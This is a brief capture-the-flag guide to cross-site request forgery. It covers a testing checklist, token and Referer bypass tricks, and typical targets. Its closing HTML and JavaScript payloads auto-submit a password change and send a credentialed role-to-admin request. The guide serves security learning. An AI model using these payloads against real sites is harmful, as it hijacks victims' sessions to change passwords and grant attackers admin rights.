# CSRF Attack Guide

## Overview
Cross-Site Request Forgery (CSRF) forces authenticated users to perform unintended actions. In CTF scenarios, you may need to forge requests that bypass CSRF protections.

## Attack Strategy

### Step 1: Identify Protected Actions
- Look for forms with state-changing operations (password change, role update, money transfer)
- Check if forms include CSRF tokens in hidden fields
- Check for SameSite cookie attributes

### Step 2: Test CSRF Protection Strength
```
# Remove CSRF token entirely
# Use empty CSRF token
# Use a different user's CSRF token
# Modify token slightly
# Change POST to GET
# Change Content-Type to text/plain
```

### Step 3: Bypass Techniques
- **No CSRF token**: Direct form submission works
- **Referer-based**: Set Referer header or use `<meta name="referrer" content="no-referrer">`
- **Token in cookie only**: Cookie injection via CRLF or subdomain
- **Weak token**: Predictable or static tokens, try reusing old tokens
- **Method override**: `POST /action` → `GET /action?_method=POST`

### Step 4: Common CSRF Targets in CTF
- Change admin password: POST /change-password
- Elevate privileges: POST /update-role
- Transfer funds: POST /transfer
- Create admin user: POST /register with isAdmin=true

## Key Payloads
```html
<!-- Auto-submit form -->
<form action="https://target/change-password" method="POST">
  <input name="new_password" value="hacked">
  <input type="submit">
</form>
<script>document.forms[0].submit()</script>

<!-- JSON CSRF with fetch -->
<script>
fetch('https://target/api/role', {
  method: 'POST',
  headers: {'Content-Type': 'text/plain'},
  body: '{"role":"admin"}',
  credentials: 'include'
})
</script>
```
